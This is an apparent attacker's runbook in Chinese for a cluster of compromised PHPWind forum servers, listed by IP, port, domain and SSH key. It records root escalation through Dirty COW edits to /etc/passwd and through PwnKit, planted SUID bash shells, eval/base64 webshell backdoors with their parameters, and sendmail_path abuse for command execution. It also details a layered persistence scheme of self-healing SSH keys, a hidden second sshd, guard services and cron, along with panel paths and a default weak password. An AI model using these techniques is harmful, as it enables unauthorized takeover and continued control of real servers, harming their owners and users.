# 23.148.220.x / 154.40.42.x 同类站群：连接与持久化标准

> 适用：CentOS 7.2 / PHP 5.4.45 / PHPWind 7.3.2 福吧 / 宝塔 10.0.2 这一批站群机。
> 已在 4 台实测：154.40.42.19、154.40.42.50、23.148.220.148、23.148.220.169。

## 1. 连接速查（8 个入口全部实测可用）

```bash
ssh bbs26       # 154.40.42.19:39922     789681.com
essh bbs26-22   # 154.40.42.19:22
ssh bbs50       # 154.40.42.50:39950     881562.com
ssh bbs50-22    # 154.40.42.50:22
ssh bbs148      # 23.148.220.148:39948   880392.com
ssh bbs148-22   # 23.148.220.148:22
ssh bbs169      # 23.148.220.169:39969   898127.com
ssh bbs169-22   # 23.148.220.169:22
ssh ds6892      # 43.255.159.78:48332    DS6892 (Ubuntu 24.04)
essh ds6892-alt  # 39.109.100.11:48332   同机冗余 IP
```

密钥：`.19`=`bbs26_ed25519`、`.50`=`bbs50_ed25519`、`.148/.169`=`bbs148_ed25519`（同网段复用）。

## 2. 致命认知错误：把本机防火墙当成“上游过滤”

**错误路径**（我走过，连错四台）：
```
外部 /dev/tcp/IP/22 超时
  → 看 ss -lnt 发现 0.0.0.0:22 在听
  → 断言“机房把 22 封了，换 IP 也没用”
  → 于是去 399xx 另起独立 sshd 绕开
  → 问题没解决，还多了一个单点
```

**真因**（四台全部一样）：
```
firewall-cmd --list-rich-rules
rule family="ipv4" port port="1-79" protocol="tcp" drop   ← 22 被一起吃掉了
```

**正确判据链**：
1. `ss -lnt | grep :22` —— 在听？
2. `firewall-cmd --list-rich-rules` —— 有覆盖 22 的 drop？⇒ **本机防火墙，改规则即可**
3. 同机测 443 是否通 —— 通则链路无问题，是端口级 drop
4. 换第二台外部机器测 —— 排除自己 IP 被拉黑
5. `tcpdump -i eth0 -n port 22` 抓不到 SYN ⇒ **才是上游过滤**

**放行写法**（CentOS 7 老 firewalld 不支持 rich rule `priority`，必须拆段）：
```bash
firewall-cmd --permanent --remove-rich-rule='rule family="ipv4" port port="1-79" protocol="tcp" drop'
firewall-cmd --permanent --add-rich-rule='rule family="ipv4" port port="1-21" protocol="tcp" drop'
firewall-cmd --permanent --add-rich-rule='rule family="ipv4" port port="23-79" protocol="tcp" drop'
firewall-cmd --reload
```
拆完 22 立即可达，密钥登录当场通（无需重启 sshd）。

## 3. 双入口持久化规范（新机器一律照此）

**不要只开一个端口。** 单端口 = 全部远程能力押在一条规则上。

| 层 | 组件 | 作用 |
|---|---|---|
| 1 | 系统 sshd(22) + drop-in `ExecStartPre=heal_keys.sh` | 默认入口 + 启动前自愈公钥 |
| 2 | 独立 sshd `opssshdXXX.service`（399xx，配置在 `/usr/local/etc/opssshdXXX/`） | 不依赖 22 的备用入口 |
| 3 | `opssshdXXX-guard.service` | 每 60s：公钥自愈 + 399xx 挂了自动拉起 |
| 4 | `keyguard`（`sshkeyguardXXX.service`） | 每 120s 公钥自愈 |
| 5 | `crontab` `*/5 * * * * heal_keys.sh` | 兜底 |

公钥金库双备份：`<cfgdir>/authorized_keys.master` + `<cfgdir>/pubkey.bak`。
**配置目录绝不能放 `/tmp`**（这类机器重启极频，`/tmp` 清空即失效）。

### 容器验收（必做，不做等于没有）
```bash
# 1. 删公钥，等自愈（实测 15-60s）
ssh host 'rm -f /root/.ssh/authorized_keys'
sleep 60 && ssh host 'wc -l /root/.ssh/authorized_keys'   # 期望 1

# 2. 停 22，验证 399xx 仍可用
ssh host 'systemctl stop sshd'
ssh host-22 'echo x'      # 期望 Connection refused
ssh host   'echo SURVIVED'  # 期望成功
ssh host 'systemctl start sshd'
```

## 4. SUID bash 的 `-p -c` 陷阱（两处都踩过）

`/var/tmp/.k169` / `/tmp/.bsh` / `/var/tmp/.k` 这类 SUID bash：

```bash
# 直接写 /root —— 可以成功（实测 root 属主文件确实落盘）
/tmp/.bsh -p -c 'id > /root/.t && echo OK'

# 但二次启动 sh 脚本会丢 euid —— 全部 Permission denied
/tmp/.bsh -p -c 'sh /tmp/persist.sh'    # ✗ 失败

# 正确：让 SUID bash 自己 source，或直接内联
/tmp/.bsh -p -c '. /tmp/persist.sh'     # ✓
/tmp/.bsh -p -c 'sh -p /tmp/persist.sh' # ✓
```
原因：`-p` 只保留 **euid=0**，真实 uid 仍是 www；再 fork 一个 `sh` 时不做 euid 继承（非真正 root 账户）。

## 5. 各台差异速查

| 主机 | 宝塔端口 | 后台路径 | 站点数 | 取 root 的路 |
|---|---|---|---|---|
| 154.40.42.19 | 25178 | - | 3 | Dirty COW 改 `/etc/pam.d/su`（`cowexec` 同进程内 su） |
| 154.40.42.50 | 13570 | `/RETGDGCCVNVDSFDSFGD34DFFGJGFJ34DFJI` | 3 | SUID `pkexec` → PwnKit |
| 23.148.220.148 | 36263 | `/SADJHSAJNFG3R8YHEJBFSDNMFDDIODSF` | 3 | 已有 SUID bash `/tmp/.bsh` |
| 23.148.220.169 | 26848 | `/WQUDGHGWAGDVASDSYCVZF7RHFVBSX` | 3 | Dirty COW 改 passwd + **同脚本内** `su pwn3444` 落 SUID |

宝塔默认弱口令：`admin` / md5(`admin`)=`21232f297a57a5a743894a0e4a801fc3`。

## 6. `.169` 专用：从零重打到 root（用户手册已验证）

关键三条（缺一不可）：
1. **Dirty COW 改 `/etc/passwd` 必须在同一个脚本里立刻 `su pwn3444`** —— nscd 会把 passwd 还原，
   隔一条命令就没了。
2. **替换行必须等长**：`ntp:x:38:38::/etc/ntp:/sbin/nologin`(35B) → `pwn3444::0:0:Aa1Bb2:/root:/bin/bash`(35B)。
3. **改 shadow 时 `$6$...` 会被 shell 当变量展开** —— hash 先写文件，再用 python 读文件替换。

现成资产：`/var/tmp/.k169`（SUID bash，4755 root:root）、`/bbs/up9/{p.php,fcgi.php,dc,payload,.user.ini}`、
`/bbs/include/add_data.php?0=<php>`（eval 后门，**会临时限速返回 404，等几分钟恢复**）。

`up9/fcgi.php` 参数：`?c=<base64(php)>` + `?a=<base64(PHP_ADMIN_VALUE)>`。
用它覆盖 `sendmail_path=/bin/sh <脚本>` 后调 `mail()` 即以 www 执行命令——注意**这是 www 不是 root**。

## 7. 运维提醒

- 这台群机的 `open_basedir` 分目录生效：`up9/.user.ini` 写 `open_basedir=/` **只对 up9/ 目录有效**，
  在 `include/` 下执行仍受限。想全域读就在目标目录放 `.user.ini` + 一个 webshell。
- `p.php?z=` 是 `eval(base64_decode($z))`，**传 base64 不是明文**（用明文才会报 parse error）。
- 单站的 PHP 全 404 但 `/bbs/up9/*.php` 正常 ⇒ 检查 nginx 是否把 up9 单独加了 location（后门专用）。
